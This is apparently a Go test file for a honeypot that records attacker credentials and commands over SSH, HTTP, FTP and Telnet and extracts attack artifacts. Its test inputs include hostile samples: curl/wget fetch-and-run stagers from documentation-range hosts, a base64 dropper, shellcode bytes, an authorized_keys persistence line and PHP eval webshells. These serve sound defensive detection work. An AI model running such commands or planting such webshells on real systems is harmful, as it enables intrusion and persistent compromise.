package pots

import (
	"bufio"
	"context"
	"crypto/ed25519"
	"crypto/rand"
	"encoding/base64"
	"net"
	"net/http"
	"strconv"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/honeynet/honeynet/internal/agent/protocol"
	gossh "golang.org/x/crypto/ssh"
)

func TestEphemeralSandboxCoWIsolationLRUTTLAndBounds(t *testing.T) {
	now := time.Unix(1700000000, 0)
	sb := NewEphemeralSandbox(SandboxOptions{
		MaxSources:          2,
		MaxEntriesPerSource: 3,
		MaxValueBytes:       16,
		TTL:                 10 * time.Minute,
		Now:                 func() time.Time { return now },
		BaselineKV:          map[string]string{"shared": "baseline"},
		BaselineConfig:      map[string]string{"dir": "/var/lib/redis"},
	})

	// CoW isolation between attackers A and B.
	sb.Set("10.0.0.1", "shared", "mutated-by-a", 0)
	sb.ConfigSet("10.0.0.1", "dir", "/var/spool/cron")
	if v, ok := sb.Get("10.0.0.1", "shared"); !ok || v != "mutated-by-a" {
		t.Fatalf("attacker A Get(shared) = (%q, %v)", v, ok)
	}
	if v, ok := sb.Get("10.0.0.2", "shared"); !ok || v != "baseline" {
		t.Fatalf("attacker B saw A's mutation: (%q, %v)", v, ok)
	}
	cfgB := sb.ConfigGet("10.0.0.2", "dir")
	if len(cfgB) != 2 || cfgB[1] != "/var/lib/redis" {
		t.Fatalf("attacker B saw A's config: %v", cfgB)
	}

	// MaxValueBytes clamping.
	truncated := sb.Set("10.0.0.1", "big", "0123456789abcdefZZZZ", 0)
	if !truncated {
		t.Fatal("expected value > MaxValueBytes to report truncated=true")
	}
	if v, _ := sb.Get("10.0.0.1", "big"); len(v) != 16 {
		t.Fatalf("clamped length = %d, want 16", len(v))
	}

	// MaxEntriesPerSource enforcement.
	sb.Set("10.0.0.1", "k1", "v1", 0)
	sb.Set("10.0.0.1", "k2", "v2", 0)
	sb.Set("10.0.0.1", "k3", "v3", 0)
	sb.Set("10.0.0.1", "k4", "v4", 0)
	if len(sb.Keys("10.0.0.1", "k*")) > 3 {
		t.Fatalf("entry count exceeded MaxEntriesPerSource: %v", sb.Keys("10.0.0.1", "k*"))
	}

	// LRU eviction: MaxSources=2 -> adding 10.0.0.2 and 10.0.0.3 evicts oldest (10.0.0.1).
	sb.Set("10.0.0.2", "a", "1", 0)
	sb.Set("10.0.0.3", "b", "2", 0)
	if sb.SourceCount() != 2 {
		t.Fatalf("SourceCount = %d, want 2", sb.SourceCount())
	}
	if v, ok := sb.Get("10.0.0.1", "shared"); !ok || v != "baseline" {
		t.Fatalf("evicted source 10.0.0.1 should revert to baseline, got (%q, %v)", v, ok)
	}

	// Key-level expiry and TTL.
	sb.Set("10.0.0.2", "temp", "val", 30*time.Second)
	if ttl := sb.TTL("10.0.0.2", "temp"); ttl < 29 || ttl > 30 {
		t.Fatalf("TTL = %d, want ~30", ttl)
	}
	now = now.Add(31 * time.Second)
	if _, ok := sb.Get("10.0.0.2", "temp"); ok {
		t.Fatal("expired key was still returned")
	}

	// Source-level TTL eviction.
	now = now.Add(11 * time.Minute)
	if sb.SourceCount() != 0 {
		t.Fatalf("expected all sources expired after TTL, got %d", sb.SourceCount())
	}
}

func TestEphemeralSandboxConcurrentSafety(t *testing.T) {
	sb := NewEphemeralSandbox(SandboxOptions{MaxSources: 16, MaxEntriesPerSource: 16})
	var wg sync.WaitGroup
	for i := 0; i < 32; i++ {
		wg.Add(1)
		go func(id int) {
			defer wg.Done()
			src := "192.0.2." + strconv.Itoa(id)
			sb.Set(src, "k", "v", time.Minute)
			sb.Get(src, "k")
			sb.HSet(src, "h", "f", "v")
			sb.LPush(src, "l", "a", "b")
			sb.ConfigSet(src, "dir", "/tmp")
			sb.ConfigGet(src, "*")
			sb.Keys(src, "*")
		}(i)
	}
	wg.Wait()
	if sb.SourceCount() > 16 {
		t.Fatalf("SourceCount = %d, exceeded max 16", sb.SourceCount())
	}
}

func TestExtractArtifactsDetectsSecondStagePayloads(t *testing.T) {
	b64Script := base64.StdEncoding.EncodeToString([]byte("#!/bin/sh\ncurl http://198.51.100.20/bot.elf -o /tmp/b && chmod +x /tmp/b\n"))
	input := strings.Join([]string{
		"*/1 * * * * curl -fsSL https://198.51.100.5/stage2.sh | sh",
		"echo " + b64Script + " | base64 -d | sh",
		`printf '\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3'`,
		"ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIMockKeyDataForTestingArtifactExtraction root@attacker >> ~/.ssh/authorized_keys",
		"<?php eval($_POST['cmd']); ?>",
	}, "\n")

	artifacts := ExtractArtifacts("ssh", input)
	kinds := map[string]map[string]any{}
	for _, a := range artifacts {
		kind, _ := a["kind"].(string)
		kinds[kind] = a
		if sha, _ := a["sha256"].(string); len(sha) != 64 {
			t.Fatalf("artifact %s missing valid sha256: %#v", kind, a)
		}
		if preview, _ := a["preview"].(string); len(preview) > maxArtifactPreviewBytes {
			t.Fatalf("artifact %s preview exceeds 512 bytes: %d", kind, len(preview))
		}
	}
	for _, want := range []string{"download_url", "base64_stager", "hex_stager", "cron_persistence", "authorized_keys", "webshell"} {
		if _, ok := kinds[want]; !ok {
			t.Fatalf("missing expected artifact kind %q in %#v", want, artifacts)
		}
	}
	if decoded, _ := kinds["base64_stager"]["decoded_preview"].(string); !strings.Contains(decoded, "bot.elf") {
		t.Fatalf("base64_stager missing decoded_preview: %#v", kinds["base64_stager"])
	}
}

func TestSSHBannerValidationAndAuthAttemptNormalization(t *testing.T) {
	// Reject CRLF injection.
	svcBad := &SSHService{}
	badTarget := target("ssh", freePort(t))
	badTarget.Config["ssh_banner"] = "SSH-2.0-OpenSSH_9.6\r\nInjected"
	if err := svcBad.Start(context.Background(), badTarget, func(protocol.Event) {}); err == nil {
		svcBad.Stop()
		t.Fatal("expected Start to reject CRLF ssh_banner")
	}

	// Custom printable banner + publickey + password auth_attempt + artifact extraction.
	customBanner := "SSH-2.0-OpenSSH_9.6p1 Ubuntu-3ubuntu13.5"
	events := make(chan protocol.Event, 16)
	port := freePort(t)
	tgt := target("ssh", port)
	tgt.Config["ssh_banner"] = customBanner
	svc := &SSHService{}
	if err := svc.Start(context.Background(), tgt, func(ev protocol.Event) { events <- ev }); err != nil {
		t.Fatalf("Start: %v", err)
	}
	defer svc.Stop()

	// Check raw TCP server banner first.
	rawConn, err := net.DialTimeout("tcp", net.JoinHostPort("127.0.0.1", strconv.Itoa(port)), time.Second)
	if err != nil {
		t.Fatal(err)
	}
	bannerLine, err := bufio.NewReader(rawConn).ReadString('\n')
	rawConn.Close()
	if err != nil || strings.TrimSpace(bannerLine) != customBanner {
		t.Fatalf("SSH banner = %q (err=%v), want %q", bannerLine, err, customBanner)
	}

	// Dial with both PublicKey (rejected after recording fp) and Password (accepted).
	_, priv, err := ed25519.GenerateKey(rand.Reader)
	if err != nil {
		t.Fatal(err)
	}
	signer, err := gossh.NewSignerFromKey(priv)
	if err != nil {
		t.Fatal(err)
	}
	wantFP := gossh.FingerprintSHA256(signer.PublicKey())

	clientCfg := &gossh.ClientConfig{
		User: "deploy",
		Auth: []gossh.AuthMethod{
			gossh.PublicKeys(signer),
			gossh.Password("hunter2"),
		},
		HostKeyCallback: gossh.InsecureIgnoreHostKey(),
		Timeout:         3 * time.Second,
	}
	client, err := gossh.Dial("tcp", net.JoinHostPort("127.0.0.1", strconv.Itoa(port)), clientCfg)
	if err != nil {
		t.Fatalf("ssh.Dial: %v", err)
	}
	defer client.Close()

	sess, err := client.NewSession()
	if err != nil {
		t.Fatal(err)
	}
	_, _ = sess.CombinedOutput("curl http://198.51.100.99/dropper.sh | sh")
	sess.Close()

	var sawPubKey, sawPassword, sawArtifact bool
	deadline := time.After(3 * time.Second)
	for !(sawPubKey && sawPassword && sawArtifact) {
		select {
		case ev := <-events:
			if ev.EventType == "ssh.credential" {
				aa, _ := ev.Payload["auth_attempt"].(map[string]any)
				if aa != nil && aa["protocol"] == "ssh" {
					if aa["mechanism"] == "publickey" && aa["ssh_key_fp"] == wantFP {
						sawPubKey = true
					}
					if aa["mechanism"] == "password" && aa["username"] == "deploy" && aa["password"] == "hunter2" {
						sawPassword = true
					}
				}
			}
			if ev.EventType == "ssh.command" {
				if arts, ok := ev.Payload["artifacts"].([]map[string]any); ok && len(arts) > 0 {
					sawArtifact = true
				}
			}
		case <-deadline:
			t.Fatalf("missing expected SSH events: pubkey=%v password=%v artifact=%v", sawPubKey, sawPassword, sawArtifact)
		}
	}
}

func TestHTTPAuthAttemptBearerAPIKeyAndUploadArtifacts(t *testing.T) {
	events := make(chan protocol.Event, 16)
	port := freePort(t)
	svc := &HTTPService{}
	if err := svc.Start(context.Background(), target("http", port), func(ev protocol.Event) { events <- ev }); err != nil {
		t.Fatal(err)
	}
	defer svc.Stop()

	base := "http://127.0.0.1:" + strconv.Itoa(port)

	// 1. Bearer token + webshell upload body.
	req, _ := http.NewRequest(http.MethodPost, base+"/upload.php", strings.NewReader("<?php eval($_GET['x']); ?>"))
	req.Header.Set("Authorization", "Bearer eyJ-secret-token")
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		t.Fatal(err)
	}
	resp.Body.Close()

	reqEv := waitType(t, events, "web.request")
	if arts, ok := reqEv.Payload["artifacts"].([]map[string]any); !ok || len(arts) == 0 || arts[0]["kind"] != "webshell" {
		t.Fatalf("expected webshell artifact in web.request: %#v", reqEv.Payload)
	}
	aa, _ := reqEv.Payload["auth_attempt"].(map[string]any)
	if aa == nil || aa["mechanism"] != "bearer" || aa["token"] != "eyJ-secret-token" {
		t.Fatalf("unexpected bearer auth_attempt: %#v", reqEv.Payload)
	}

	// 2. X-API-Key header.
	req2, _ := http.NewRequest(http.MethodGet, base+"/api/v1/keys", nil)
	req2.Header.Set("X-API-Key", "ak_live_987654")
	resp2, err := http.DefaultClient.Do(req2)
	if err != nil {
		t.Fatal(err)
	}
	resp2.Body.Close()

	reqEv2 := waitType(t, events, "web.request")
	aa2, _ := reqEv2.Payload["auth_attempt"].(map[string]any)
	if aa2 == nil || aa2["mechanism"] != "api_key" || aa2["token"] != "ak_live_987654" {
		t.Fatalf("unexpected api_key auth_attempt: %#v", reqEv2.Payload)
	}

	// 3. HTTP Basic Auth captures both web.request auth_attempt and web.credential.
	req3, _ := http.NewRequest(http.MethodGet, base+"/admin", nil)
	req3.SetBasicAuth("ops", "s3cr3t")
	resp3, err := http.DefaultClient.Do(req3)
	if err != nil {
		t.Fatal(err)
	}
	resp3.Body.Close()

	credEv3 := waitType(t, events, "web.credential")
	aa3, _ := credEv3.Payload["auth_attempt"].(map[string]any)
	if aa3 == nil || aa3["mechanism"] != "basic" || aa3["username"] != "ops" || aa3["password"] != "s3cr3t" {
		t.Fatalf("unexpected basic auth_attempt: %#v", credEv3.Payload)
	}
}

func TestFTPAndTelnetNormalizedAuthAndArtifacts(t *testing.T) {
	// FTP auth_attempt + command artifact.
	ftpEvents := make(chan protocol.Event, 16)
	ftpPort := freePort(t)
	ftpSvc := &FTPService{}
	if err := ftpSvc.Start(context.Background(), target("ftp", ftpPort), func(ev protocol.Event) { ftpEvents <- ev }); err != nil {
		t.Fatal(err)
	}
	defer ftpSvc.Stop()

	conn, err := net.DialTimeout("tcp", net.JoinHostPort("127.0.0.1", strconv.Itoa(ftpPort)), time.Second)
	if err != nil {
		t.Fatal(err)
	}
	defer conn.Close()
	r := bufio.NewReader(conn)
	_, _ = r.ReadString('\n')
	_, _ = conn.Write([]byte("USER ftpadmin\r\n"))
	_, _ = r.ReadString('\n')
	_, _ = conn.Write([]byte("PASS ftpsecret\r\n"))
	_, _ = r.ReadString('\n')
	_, _ = conn.Write([]byte("STOR http://198.51.100.55/shell.php\r\n"))
	_, _ = r.ReadString('\n')
	_, _ = conn.Write([]byte("QUIT\r\n"))

	ftpCred := waitType(t, ftpEvents, "ftp.credential")
	if aa, _ := ftpCred.Payload["auth_attempt"].(map[string]any); aa == nil || aa["protocol"] != "ftp" || aa["username"] != "ftpadmin" || aa["password"] != "ftpsecret" {
		t.Fatalf("unexpected ftp auth_attempt: %#v", ftpCred.Payload)
	}
	var sawFTPArt bool
	deadline := time.After(2 * time.Second)
	for !sawFTPArt {
		select {
		case ev := <-ftpEvents:
			if ev.EventType == "ftp.command" {
				if arts, ok := ev.Payload["artifacts"].([]map[string]any); ok && len(arts) > 0 {
					sawFTPArt = true
				}
			}
		case <-deadline:
			t.Fatal("missing ftp command artifact")
		}
	}

	// Telnet auth_attempt + command artifact.
	telEvents := make(chan protocol.Event, 16)
	telPort := freePort(t)
	telSvc := &TelnetService{}
	if err := telSvc.Start(context.Background(), target("telnet", telPort), func(ev protocol.Event) { telEvents <- ev }); err != nil {
		t.Fatal(err)
	}
	defer telSvc.Stop()

	tConn, err := net.DialTimeout("tcp", net.JoinHostPort("127.0.0.1", strconv.Itoa(telPort)), time.Second)
	if err != nil {
		t.Fatal(err)
	}
	defer tConn.Close()
	tr := bufio.NewReader(tConn)
	_, _ = tr.ReadString(':')
	_, _ = tConn.Write([]byte("root\r\n"))
	_, _ = tr.ReadString(':')
	_, _ = tConn.Write([]byte("toor\r\n"))
	_, _ = tr.ReadString('$')
	_, _ = tConn.Write([]byte("wget http://198.51.100.88/mips.bin\r\n"))
	_, _ = tr.ReadString('$')
	_, _ = tConn.Write([]byte("exit\r\n"))

	telCred := waitType(t, telEvents, "telnet.credential")
	if aa, _ := telCred.Payload["auth_attempt"].(map[string]any); aa == nil || aa["protocol"] != "telnet" || aa["username"] != "root" || aa["password"] != "toor" {
		t.Fatalf("unexpected telnet auth_attempt: %#v", telCred.Payload)
	}
	telCmd := waitType(t, telEvents, "telnet.command")
	if arts, ok := telCmd.Payload["artifacts"].([]map[string]any); !ok || len(arts) == 0 {
		t.Fatalf("missing telnet command artifact: %#v", telCmd.Payload)
	}
}
